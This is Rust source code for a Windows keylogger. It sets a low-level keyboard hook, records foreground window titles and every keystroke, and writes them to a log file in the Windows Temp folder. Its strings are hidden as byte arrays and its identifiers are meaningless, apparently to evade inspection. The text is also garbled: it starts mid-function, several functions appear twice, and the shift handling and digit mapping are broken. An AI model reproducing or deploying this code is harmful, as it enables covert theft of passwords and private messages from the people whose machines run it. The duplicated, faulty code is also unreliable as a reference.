    let x17: String = x16.iter().map(|&c| c as char).collect();
    if let Ok(mut x18) = OpenOptions::new().create(true).append(true).open(&x17) {
        writeln!(x18, "{}", x15).unwrap();
    }
}

unsafe fn a2() {
    UnhookWindowsHookEx(x2)
}

fn main(){
    unsafe{
        let x19: String = [91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100].iter().map(|&c| c as char).collect();
        println!("{}", x19);

        let x20 = GetModuleHandleW(null_mut());

        if x20.is_null() {
             let x21: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101].iter().map(|&c| c as char).collect();
             println!("{}", x21);
             return;
        }

        x2 = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(a0),
            x20,
            0,
        );

        if x2.is_null() {
             let x22: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107].iter().map(|&c| c as char).collect();
             println!("{}", x22);
             return;
        }

        let x23: String = [91, 42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116].iter().map(|&c| c as char).collect();
        println!("{}", x23);

        let mut x24 = std::mem::zeroed();
        while GetMessageW(&mut x24, null_mut(), 0, 0) > 0{
            TranslateMessage(&x24);
            DispatchMessageW(&x24);
        }

        a2();
    }
}

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT,
    WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
    VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM
};

static mut x0: bool = false;
static mut x1: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x2: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn a0(x3: i32, x4: WPARAM, x5: LPARAM) -> LRESULT {
    if x3 == HC_ACTION {
        let x6 = &*(x5 as *const KBDLLHOOKSTRUCT);
        if x4 == WM_KEYDOWN as usize || x4 == WM_SYSKEYDOWN as usize {
            let x7 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;

            let x8 = GetForegroundWindow();
            if x8 != x1 {
                x1 = x8;
                let mut x9 = vec
![0u16; 256];
                GetWindowTextW(x8, x9.as_mut_ptr()
, 256);
                let x10 = String::from_utf16_lossy(&x9);
                let x11: String = [
                    10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32, 93, 10
                ].iter().map(|&c| c as char).collect();
                let x12 = format!("{}{}", x11, x10.trim_end_matches('\0'));
                a1(&x12);
            }

            let x13 = x6.vkCode as i32;
            let x14: String;
            
            match x13 {
                0x41 => {
                     x14 = if x0 { "A" } else { "a" }.to_string();
                     let _ = x14;
                }
                0x42 => { x14 = if x0 { "B" } else { "b" }.to_string(); }
                0x43 => { x14 = if x0 { "C" } else { "c" }.to_string(); }
                0x44 => { x14 = if x0 { "D" } else { "d" }.to_string(); }
                0x45 => { x14 = if x0 { "E" } else { "e" }.to_string(); }
                0x46 => { x14 = if x0 { "F" } else { "f" }.to_string(); }
                0x47 => { x14 = if x0 { "G" } else { "g" }.to_string(); }
                0x48 => { x14 = if x0 { "H" } else { "h" }.to_string(); }
                0x49 => { x14 = if x0 { "I" } else { "i" }.to_string(); }
                0x4A => { x14 = if x0 { "J" } else { "j" }.to_string(); }
                0x4B => { x14 = if x0 { "K" } else { "k" }.to_string(); }
                0x4C => { x14 = if x0 { "L" } else { "l" }.to_string(); }
                0x4D => { x14 = if x0 { "M" } else { "m" }.to_string(); }
                0x4E => { x14 = if x0 { "N" } else { "n" }.to_string(); }
                0x4F => { x14 = if x0 { "O" } else { "o" }.to_string(); }
                0x50 => { x14 = if x0 { "P" } else { "p" }.to_string(); }
                0x51 => { x14 = if x0 { "Q" } else { "q" }.to_string(); }
                0x52 => { x14 = if x0 { "R" } else { "r" }.to_string(); }
                0x53 => { x14 = if x0 { "S" } else { "s" }.to_string(); }
                0x54 => { x14 = if x0 { "T" } else { "t" }.to_string(); }
                0x55 => { x14 = if x0 { "U" } else { "u" }.to_string(); }
                0x56 => { x14 = if x0 { "V" } else { "v" }.to_string(); }
                0x57 => { x14 = if x0 { "W" } else { "w" }.to_string(); }
                0x58 => { x14 = if x0 { "X" } else { "x" }.to_string(); }
                0x59 => { x14 = if x0 { "Y" } else { "y" }.to_string(); }
                0x5A => { x14 = if x0 { "Z" } else { "z" }.to_string(); }
                VK_SLEEP => { x14 = [83, 76, 69, 69, 80, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_NUMPAD0 => { x14 = "0".to_string(); }
                VK_NUMPAD1 => { x14 = "1".to_string(); }
                VK_NUMPAD2 => { x14 = "2".to_string(); }
                VK_NUMPAD3 => { x14 = "3".to_string(); }
                VK_NUMPAD4 => { x14 = "4".to_string(); }
                VK_NUMPAD5 => { x14 = "5".to_string(); }
                VK_NUMPAD6 => { x14 = "6".to_string(); }
                VK_NUMPAD7 => { x14 = "7".to_string(); }
                VK_NUMPAD8 => { x14 = "8".to_string(); }
                VK_NUMPAD9 => { x14 = "9".to_string(); }
                VK_MULTIPLY => { x14 = "*".to_string(); }
                VK_ADD => { x14 = "+".to_string(); }
                VK_SEPARATOR => { x14 = "-".to_string(); }
                VK_SUBTRACT => { x14 = "-".to_string(); }
                VK_DECIMAL => { x14 = ".".to_string(); }
                VK_DIVIDE => { x14 = "/".to_string(); }
                0x70 => { x14 = [91, 70, 49, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x71 => { x14 = [91, 70, 50, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x72 => { x14 = [91, 70, 51, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x73 => { x14 = [91, 70, 52, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x74 => { x14 = [91, 70, 53, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x75 => { x14 = [91, 70, 54, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x76 => { x14 = [91, 70, 55, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x77 => { x14 = [91, 70, 56, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x78 => { x14 = [91, 70, 57, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x79 => { x14 = [91, 70, 49, 48, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x7A => { x14 = [91, 70, 49, 49, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x7B => { x14 = [91, 70, 49, 50, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x7C => { x14 = [91, 70, 49, 51, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x7D => { x14 = [91, 70, 49, 52, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x7E => { x14 = [91, 70, 49, 53, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x7F => { x14 = [91, 70, 49, 54, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x80 => { x14 = [91, 70, 49, 55, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x81 => { x14 = [91, 70, 49, 56, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x82 => { x14 = [91, 70, 49, 57, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x83 => { x14 = [91, 70, 50, 48, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x84 => { x14 = [91, 70, 50, 49, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x85 => { x14 = [91, 70, 50, 50, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x86 => { x14 = [91, 70, 50, 51, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x87 => { x14 = [91, 70, 50, 52, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_NUMLOCK => { x14 = [91, 78, 85, 77, 45, 76, 79, 67, 75, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_SCROLL => { x14 = [91, 83, 67, 82, 79, 76, 76, 45, 76, 79, 67, 75, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_BACK => { x14 = [91, 66, 65, 67, 75, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_TAB => { x14 = [91, 84, 65, 66, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_CLEAR => { x14 = [91, 67, 76, 69, 65, 82, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_RETURN => { x14 = [91, 69, 78, 84, 69, 82, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_SHIFT => { x14 = [91, 83, 72, 73, 70, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_CONTROL => { x14 = [91, 67, 84, 82, 76, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_MENU => { x14 = [91, 65, 76, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_PAUSE => { x14 = [91, 80, 65, 85, 83, 69, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_CAPITAL => { x14 = [91, 67, 65, 80, 45, 76, 79, 67, 75, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_ESCAPE => { x14 = [91, 69, 83, 67, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_SPACE => { x14 = [91, 83, 80, 65, 67, 69, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_PRIOR => { x14 = [91, 80, 65, 71, 69, 85, 80, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_NEXT => { x14 = [91, 80, 65, 71, 69, 68, 79, 87, 78, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_END => { x14 = [91, 69, 78, 68, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_HOME => { x14 = [91, 72, 79, 77, 69, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_LEFT => { x14 = [91, 76, 69, 70, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_UP => { x14 = [91, 85, 80, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_RIGHT => { x14 = [91, 82, 73, 71, 72, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_DOWN => { x14 = [91, 68, 79, 87, 78, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_SELECT => { x14 = [91, 83, 69, 76, 69, 67, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_PRINT => { x14 = [91, 80, 82, 73, 78, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_SNAPSHOT => { x14 = [91, 80, 82, 84, 83, 67, 82, 78, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_INSERT => { x14 = [91, 73, 78, 83, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_DELETE => { x14 = [91, 68, 69, 76, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_HELP => { x14 = [91, 72, 69, 76, 80, 93].iter().map(|&c| c as char).collect::<String>(); }
                0x30 => { x14 = if x0 { "!" } else { "1" }.to_string(); }
                0x31 => { x14 = if x0 { "@" } else { "2" }.to_string(); }
                0x32 => { x14 = if x0 { "#" } else { "3" }.to_string(); }
                0x33 => { x14 = if x0 { "$" } else { "4" }.to_string(); }
                0x34 => { x14 = if x0 { "%" } else { "5" }.to_string(); }
                0x35 => { x14 = if x0 { "^" } else { "6" }.to_string(); }
                0x36 => { x14 = if x0 { "&" } else { "7" }.to_string(); }
                0x37 => { x14 = if x0 { "*" } else { "8" }.to_string(); }
                0x38 => { x14 = if x0 { "(" } else { "9" }.to_string(); }
                0x39 => { x14 = if x0 { ")" } else { "0" }.to_string(); }
                VK_LWIN => { x14 = [91, 87, 73, 78, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_RWIN => { x14 = [91, 87, 73, 78, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_LSHIFT => { x14 = [91, 83, 72, 73, 70, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_RSHIFT => { x14 = [91, 83, 72, 73, 70, 84, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_LCONTROL => { x14 = [91, 67, 84, 82, 76, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_RCONTROL => { x14 = [91, 67, 84, 82, 76, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_OEM_1 => { x14 = if x0 { ":" } else { ";" }.to_string(); }
                VK_OEM_PLUS => { x14 = if x0 { "+" } else { "=" }.to_string(); }
                VK_OEM_COMMA => { x14 = if x0 { "<" } else { "," }.to_string(); }
                VK_OEM_MINUS => { x14 = if x0 { "_" } else { "-" }.to_string(); }
                VK_OEM_PERIOD => { x14 = if x0 { ">" } else { "." }.to_string(); }
                VK_OEM_2 => { x14 = if x0 { "?" } else { "/" }.to_string(); }
                VK_OEM_3 => { x14 = if x0 { "~" } else { "`" }.to_string(); }
                VK_OEM_4 => { x14 = if x0 { "{" } else { "[" }.to_string(); }
                VK_OEM_5 => { x14 = if x0 { "\\" } else { "|" }.to_string(); }
                VK_OEM_6 => { x14 = if x0 { "}" } else { "]" }.to_string(); }
                VK_OEM_7 => { x14 = if x0 { "\"" } else { "'" }.to_string(); }
                VK_PLAY => { x14 = [91, 80, 76, 65, 89, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_ZOOM => { x14 = [91, 90, 79, 79, 77, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_OEM_CLEAR => { x14 = [91, 67, 76, 69, 65, 82, 93].iter().map(|&c| c as char).collect::<String>(); }
                VK_CANCEL => { x14 = [91, 67, 84, 82, 76, 45, 67, 93].iter().map(|&c| c as char).collect::<String>(); }
                _ => { x14 = [91, 85, 78, 75, 78, 79, 87, 78, 93].iter().map(|&c| c as char).collect::<String>(); }
            }
            
            a1(&x14);
        }

        if x4 == WM_KEYUP as usize && (x6.vkCode == VK_LSHIFT as u32 || x6.vkCode == VK_RSHIFT as u32) {
            x0 = false;
        }
    }

    CallNextHookEx(x2, x3, x4, x5)
}

fn a1(x15: &str) {
    let x16: Vec<u8> = vec
![67, 58, 92, 87, 105, 110, 100, 111, 119, 115, 92, 84, 101, 109, 112, 92, 108, 111, 103, 46, 116, 120, 116];
    let x17: String = x16.iter().map(|&c| c as char).collect();
    if let Ok(mut x18) = OpenOptions::new().create(true).append(true).open(&x17) {
        writeln!(x18, "{}", x15).unwrap();
    }
}

unsafe fn a2() {
    UnhookWindowsHookEx(x2)
}

fn main(){
    unsafe{
        let x19: String = [91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100].iter().map(|&c| c as char).collect();
        println!("{}", x19);

        let x20 = GetModuleHandleW(null_mut());

        if x20.is_null() {
             let x21: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101].iter().map(|&c| c as char).collect();
             println!("{}", x21);
             return;
        }

        x2 = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(a0),
            x20,
            0,
        );

        if x2.is_null() {
             let x22: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107].iter().map(|&c| c as char).collect();
             println!("{}", x22);
             return;
        }

        let x23: String = [91, 42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116].iter().map(|&c| c as char).collect();
        println!("{}", x23);

        let mut x24 = std::mem::zeroed();
        while GetMessageW(&mut x24, null_mut(), 0, 0) > 0{
            TranslateMessage(&x24);
            DispatchMessageW(&x24);
        }

        a2();
    }
}
